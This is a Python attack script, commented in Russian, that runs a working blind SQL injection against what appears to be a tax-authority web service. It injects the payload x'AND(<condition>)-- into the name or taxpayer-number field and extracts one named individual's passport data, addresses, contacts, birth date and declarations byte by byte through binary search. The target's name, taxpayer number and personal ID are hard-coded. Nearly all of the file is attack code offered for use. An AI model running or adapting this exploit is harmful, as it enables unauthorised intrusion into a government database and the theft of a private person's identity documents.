"""Полные данные на одного человека: реестр + декларация (адрес, паспорт, контакты).

Канал тот же, что и в rows.py (1 бит на ответ), но инъекция идёт в слот ФИО:
приложение строит `WHERE UNP='<уnp>' AND FULL_NAME='<fio>'`, поэтому подмена
значения ФИО сохраняет фильтр по УНП — план идёт по индексу, а не по полному
просмотру 10,6 млн строк. Полезная нагрузка: `x'AND(<условие>)--` — 100 B.

Ключи строк ищутся перебором: декларация (UNP), TNS04001/TNS04004/MNS04001
(CUNP, VUNP, CLN).

    python3 person_full.py --budget 240
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import rows  # noqa: E402
from rpc import build_frame  # noqa: E402

UNP = '100682474'
FIO = 'Лесковская Тамара Афанасьевна'
CLN = '4270138B022PB8'
MAX_PAYLOAD = 100

# Кандидаты: где может лежать строка человека и какими полями берём.
SOURCES = [
    ('DECLARATION', 'UNP=100682474',
     ['FIO', 'EMAIL', 'DOP', 'STATUS', 'TYPETAX', 'TAX', 'ID', 'NSTDOK',
      'NSTOBM', 'YEAR', 'INSP', 'INSPNAME', 'LOOK', 'TICKET', 'CKFORM',
      'NNS11001', 'V1', 'V2', 'V11']),
    ('TNS04001', 'CUNP=100682474',
     ['VNAIMF', 'VNAIMP', 'VNAIMK', 'DROZHD', 'DREG', 'DLIKV', 'VADRES',
      'VPASSINF', 'VKONTAKT', 'CLN', 'VUNP', 'CUNP', 'CSTZL', 'CGRZL',
      'VNOMREG', 'VD', 'VPRIM', 'NOP', 'DOP']),
    ('TNS04001', 'CLN=\'%s\'' % CLN,
     ['VNAIMF', 'VNAIMP', 'VNAIMK', 'DROZHD', 'DREG', 'DLIKV', 'VADRES',
      'VPASSINF', 'VKONTAKT', 'CLN', 'VUNP', 'CSTZL', 'VNOMREG']),
    ('TNS04004', 'CUNP=100682474',
     ['VPADRES', 'VPASSINF', 'VNAIMP', 'CLN', 'CUNP', 'VNOMREG', 'DREG',
      'DLIKV', 'CSTZL', 'XMLADR']),
    ('TNS04004', 'CLN=\'%s\'' % CLN,
     ['VPADRES', 'VPASSINF', 'VNAIMP', 'CLN', 'VNOMREG', 'XMLADR']),
    ('MNS04001', 'CUNP=100682474',
     ['VNAIMF', 'VNAIMP', 'VNAIMK', 'DROZHD', 'DREG', 'DLIKV', 'VADRES',
      'VPASSINF', 'VKONTAKT', 'CLN', 'VUNP', 'CSTZL', 'VNOMREG']),
    ('MNS04001', 'CLN=\'%s\'' % CLN,
     ['VNAIMF', 'VNAIMP', 'VPASSINF', 'VADRES', 'VKONTAKT', 'CLN', 'VNOMREG']),
]

SLOT = {'name': 'unp'}
STATS = {'requests': 0, 'seconds': 0.0}
DEADLINE = [None]
LOGPATH = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                        '..', '..', 'data', 'grp', 'person_full.log'))


def log(msg):
    """Строка в лог и в stdout: лог переживает убийство процесса."""
    with open(LOGPATH, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
        fh.flush()
    print(msg, flush=True)


def _post(fio, unp):
    frame = build_frame(fio, unp)
    st, data, elapsed = rows.post(frame, timeout=30)
    text = data.decode('utf8', 'replace')
    if st != 200:
        raise rows.Rejected('HTTP %d' % st)
    if '//OK[' in text:
        return True, elapsed
    if 'ActionException' in text:
        return False, elapsed
    raise rows.Rejected('неожиданный ответ: %s' % text[:140])


def oracle(cond, retries=2):
    """Истина/ложь по условию; условие уходит в слот ФИО (сохраняет УНП)."""
    for attempt in range(retries + 1):
        try:
            if SLOT['name'] == 'fio':
                payload = "x'AND(%s)--" % cond
                fio, unp = payload, UNP
            else:
                payload = "%s'AND(%s)--" % (UNP, cond)
                fio, unp = FIO, payload
            size = len(payload.encode('utf-8'))
            if size > MAX_PAYLOAD:
                raise ValueError('полезная нагрузка %d B — лимит %d B' % (size, MAX_PAYLOAD))
            ok, elapsed = _post(fio, unp)
            STATS['requests'] += 1
            STATS['seconds'] += elapsed
            return ok
        except rows.Rejected:
            raise
        except Exception:
            if attempt == retries:
                raise
            time.sleep(0.5)
    return False


def find_byte(expr, pos):
    """Байт символа в позиции pos: блоки регистра, затем двоичный поиск."""
    def rng(a, b):
        return oracle('ASCII(SUBSTR(%s,%d,1))BETWEEN %d AND %d' % (expr, pos, a, b))

    if not rng(1, 255):
        return None
    if rng(224, 255):
        lo, hi = 224, 255
    elif rng(192, 223):
        lo, hi = 192, 223
    elif rng(32, 32):
        return 32
    else:
        lo, hi = 1, 255
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if rng(mid, hi):
            lo = mid
        else:
            hi = mid - 1
    return lo


def value_length(expr, hi=400):
    """Длина значения: сначала верхняя граница, затем двоичный поиск."""
    def at_least(v):
        return oracle('LENGTH(%s)BETWEEN %d AND 9999' % (expr, v))

    if not at_least(1):
        return 0
    top = hi if not at_least(hi + 1) else 999
    lo, high = 1, top
    while lo < high:
        mid = (lo + high + 1) // 2
        if at_least(mid):
            lo = mid
        else:
            high = mid - 1
    return lo


def out_of_time():
    return DEADLINE[0] is not None and time.time() > DEADLINE[0]


def read_field(table, key, column, pool, maxlen=400):
    """Значение колонки строки, найденной по ключу."""
    expr = '(SELECT %s FROM %s WHERE %s)' % (column, table, key)
    try:
        length = value_length(expr, hi=maxlen)
    except Exception as exc:
        return None, 'ошибка длины: %s' % exc
    if not length:
        return '', None
    raw = list(pool.map(lambda p: find_byte(expr, p), range(1, length + 1)))
    out = bytearray()
    for value in raw:
        if value is None:
            break
        out.append(value)
    return bytes(out).decode('cp1251', 'replace'), None


def validate_slots(pool):
    """Какой слот инъекции сохраняет фильтр по УНП."""
    true_cond = 'ASCII(SUBSTR(FULL_NAME,1,1))BETWEEN 192 AND 223'
    false_cond = 'ASCII(SUBSTR(FULL_NAME,1,1))BETWEEN 224 AND 255'
    for name in ('fio', 'unp'):
        SLOT['name'] = name
        try:
            t = oracle(true_cond)
            f = oracle(false_cond)
        except Exception as exc:
            log('  слот %s: ошибка %s' % (name, exc))
            continue
        log('  слот %s: истина=%s ложь=%s' % (name, t, f))
        if t and not f:
            log('слот %s работает: истина/ложь различаются ✓' % name)
            return name
    return None


def main():
    budget = 240.0
    phase = 'full'
    for i, arg in enumerate(sys.argv):
        if arg == '--budget' and i + 1 < len(sys.argv):
            budget = float(sys.argv[i + 1])
        if arg == '--probe':
            phase = 'probe'
    started = time.time()
    DEADLINE[0] = started + budget
    open(LOGPATH, 'w').close()

    pool = ThreadPoolExecutor(max_workers=16)
    try:
        log('валидация слота инъекции…')
        slot = validate_slots(pool)
        if not slot:
            log('ни один слот не дал различия истина/ложь')
            return
        SLOT['name'] = slot

        found = []
        for table, key in [(t, k) for t, k, _ in SOURCES]:
            cond = 'EXISTS(SELECT 1 FROM %s WHERE %s)' % (table, key)
            try:
                ok = oracle(cond)
            except Exception as exc:
                log('  %-12s %-22s ошибка %s' % (table, key, exc))
                continue
            log('  %-12s %-22s %s' % (table, key, 'ЕСТЬ СТРОКА' if ok else 'нет'))
            if ok:
                found.append((table, key))
        log('найдено источников: %d' % len(found))
        if phase == 'probe':
            log('фаза проб закончена')
            return
        if not found:
            log('строки человека вне реестра не найдены')
            return

        result = {'unp': UNP, 'fio': FIO, 'sources': []}
        for table, key in found:
            fields = None
            for t, k, cols in SOURCES:
                if t == table and k == key:
                    fields = cols
                    break
            entry = {'table': table, 'key': key, 'fields': {}}
            for column in fields:
                if out_of_time():
                    entry['fields'][column] = '<время вышло>'
                    log('  %s.%s = <время вышло>' % (table, column))
                    continue
                value, err = read_field(table, key, column, pool)
                entry['fields'][column] = '<%s>' % err if err else value
                log('  %s.%s = %r' % (table, column, entry['fields'][column]))
            result['sources'].append(entry)

        result['requests'] = STATS['requests']
        result['seconds'] = round(time.time() - started, 1)
        path = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                           '..', '..', 'data', 'grp', 'person_full.json'))
        with open(path, 'w', encoding='utf-8') as fh:
            json.dump(result, fh, ensure_ascii=False, indent=1)
        log('записано: %s' % path)
        log('запросов: %d  время: %.1f s' % (STATS['requests'], result['seconds']))
    finally:
        pool.shutdown(wait=False, cancel_futures=True)


if __name__ == '__main__':
    main()
